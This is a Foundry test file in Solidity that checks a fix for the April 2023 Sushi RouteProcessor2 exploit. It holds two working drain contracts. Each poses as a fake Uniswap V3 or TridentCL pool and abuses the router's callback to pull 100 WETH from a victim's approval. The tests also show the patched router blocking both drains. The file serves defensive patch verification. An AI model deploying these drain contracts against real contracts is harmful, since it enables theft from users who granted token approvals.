// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Sushi RouteProcessor2 exploit (April 2023).
//
// The fix (patch/fix.diff) is the one Sushi shipped in RouteProcessor3: swapUniV3()
// pulls a user's input into the router before calling the pool (only from msg.sender),
// passes just abi.encode(tokenIn) as callback data, and uniswapV3SwapCallback() pays
// the pool with safeTransfer from the router's own balance instead of
// safeTransferFrom(<address from the callback data>, ...). The TridentCL pair gets the
// same change. The patched runtime in patch/runtime/<address>.hex is the patched source
// compiled with the on-chain contract's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-04-Sushi_Router_exp --match-path test/Sushi_Router_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IRouteProcessor2 {
    function processRoute(
        address tokenIn,
        uint256 amountIn,
        address tokenOut,
        uint256 amountOutMin,
        address to,
        bytes memory route
    ) external payable returns (uint256 amountOut);

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata data) external;

    function tridentCLSwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata data) external;
}

address constant ROUTER = 0x044b75f554b886A065b9567891e45c79542d7357;
IERC20Like constant WETH = IERC20Like(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
address constant LINK = 0x514910771AF9Ca656af840dff83E8264EcF986CA;
address constant VICTIM = 0x31d3243CfB54B34Fc9C73e1CB1137124bD6B13E1;
address constant NATIVE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;

/// The DeFiHackLabs attack from test/Sushi_Router_exp.sol, moved into its own contract
/// (it is its own fake Uniswap V3 pool) so it can run against both versions.
contract SushiDrain {
    function run() external {
        bytes memory route = abi.encodePacked(
            uint8(1), LINK, uint8(1), uint16(0), uint8(1), address(this), uint8(0), address(0)
        );
        IRouteProcessor2(ROUTER).processRoute(NATIVE, 0, NATIVE, 0, address(0), route);
    }

    function swap(address, bool, int256, uint160, bytes calldata) external returns (int256, int256) {
        IRouteProcessor2(ROUTER).uniswapV3SwapCallback(100 ether, 0, abi.encode(address(WETH), VICTIM));
        return (0, 0);
    }
}

/// The same attack through the TridentCL pool type (poolType 5), whose callback had the
/// identical bug.
contract SushiDrainTridentCL {
    function run() external {
        bytes memory route = abi.encodePacked(
            uint8(1), LINK, uint8(1), uint16(0), uint8(5), address(this), uint8(0), address(0)
        );
        IRouteProcessor2(ROUTER).processRoute(NATIVE, 0, NATIVE, 0, address(0), route);
    }

    function swap(address, bool, int256, uint160, bool, bytes calldata) external returns (int256, int256) {
        IRouteProcessor2(ROUTER).tridentCLSwapCallback(100 ether, 0, abi.encode(address(WETH), VICTIM));
        return (0, 0);
    }
}

/// Minimal ERC20 for the output side of the honest swap.
contract MockToken {
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// An honest Uniswap-V3-style pool (token0 = WETH, token1 = OUT, fixed 1:2 price): it sends
/// the output first, asks the caller to pay through uniswapV3SwapCallback, and checks it was
/// paid, the same contract a real pool enforces. The fork state holds no Uniswap pools.
contract HonestV3Pool {
    MockToken public immutable out;

    constructor(MockToken _out) {
        out = _out;
    }

    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160, bytes calldata data)
        external
        returns (int256 amount0, int256 amount1)
    {
        require(zeroForOne, "only WETH -> OUT");
        uint256 amountIn = uint256(amountSpecified);
        uint256 amountOut = amountIn * 2;
        out.transfer(recipient, amountOut);
        uint256 balBefore = WETH.balanceOf(address(this));
        IRouteProcessor2(msg.sender).uniswapV3SwapCallback(amountSpecified, -int256(amountOut), data);
        require(WETH.balanceOf(address(this)) >= balBefore + amountIn, "pool not paid");
        return (amountSpecified, -int256(amountOut));
    }
}

contract SushiRouterPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x044b75f554b886a065b9567891e45c79542d7357.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_007_841);
        vm.label(ROUTER, "RouteProcessor2");
        vm.label(address(WETH), "WETH");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(ROUTER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the fake pool pulls 100 WETH out of the victim.
    function test_vulnerable_drainsApprovedWETH() public {
        SushiDrain attacker = new SushiDrain();
        uint256 victimBefore = WETH.balanceOf(VICTIM);
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: victim lost", victimBefore - WETH.balanceOf(VICTIM), 18);
        assertEq(WETH.balanceOf(address(attacker)), 100 ether, "attacker stole 100 WETH");
        assertEq(WETH.balanceOf(VICTIM), victimBefore - 100 ether, "victim drained");
    }

    /// The same attack against the patched router reverts; the victim keeps its WETH and allowance.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        SushiDrain attacker = new SushiDrain();
        uint256 victimBefore = WETH.balanceOf(VICTIM);
        uint256 allowanceBefore = WETH.allowance(VICTIM, ROUTER);
        assertEq(WETH.balanceOf(ROUTER), 0, "router holds no WETH of its own");

        vm.expectRevert(bytes("SafeERC20: low-level call failed"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: victim WETH", WETH.balanceOf(VICTIM), 18);
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(WETH.balanceOf(VICTIM), victimBefore, "victim keeps its WETH");
        assertEq(WETH.allowance(VICTIM, ROUTER), allowanceBefore, "allowance untouched");
    }

    /// The TridentCL callback had the same bug: drains on the original code, reverts once patched.
    function test_patched_tridentCLDrainBlocked() public {
        uint256 victimBefore = WETH.balanceOf(VICTIM);
        uint256 snap = vm.snapshotState();
        SushiDrainTridentCL attacker = new SushiDrainTridentCL();
        attacker.run();
        assertEq(WETH.balanceOf(address(attacker)), 100 ether, "original code: TridentCL path drains too");
        vm.revertToState(snap);

        _applyPatch();
        attacker = new SushiDrainTridentCL();
        vm.expectRevert(bytes("SafeERC20: low-level call failed"));
        attacker.run();
        assertEq(WETH.balanceOf(VICTIM), victimBefore, "victim keeps its WETH");
    }

    /// An honest user's Uniswap V3 swap through processRoute still works on the patched router:
    /// the router pulls exactly amountIn from the user, pays the pool in the callback, and the
    /// user receives the output.
    function test_patched_userV3SwapStillWorks() public {
        _applyPatch();
        MockToken out = new MockToken();
        HonestV3Pool pool = new HonestV3Pool(out);
        out.mint(address(pool), 1_000 ether);

        address user = makeAddr("user");
        deal(address(WETH), user, 10 ether);
        vm.prank(user);
        WETH.approve(ROUTER, type(uint256).max);

        uint256 amountIn = 3 ether;
        // commandCode 2 (processUserERC20), token WETH, 1 pool, full share, poolType 1, pool, zeroForOne, recipient
        bytes memory route = abi.encodePacked(
            uint8(2), address(WETH), uint8(1), uint16(65535), uint8(1), address(pool), uint8(1), user
        );
        vm.prank(user);
        uint256 amountOut = IRouteProcessor2(ROUTER).processRoute(address(WETH), amountIn, address(out), 6 ether, user, route);

        emit log_named_decimal_uint("patched: user received OUT", amountOut, 18);
        assertEq(amountOut, 6 ether, "user got the output");
        assertEq(out.balanceOf(user), 6 ether);
        assertEq(WETH.balanceOf(user), 7 ether, "exactly amountIn taken from the user");
        assertEq(WETH.balanceOf(address(pool)), amountIn, "pool paid in full");
        assertEq(WETH.balanceOf(ROUTER), 0, "nothing left in the router");
    }
}
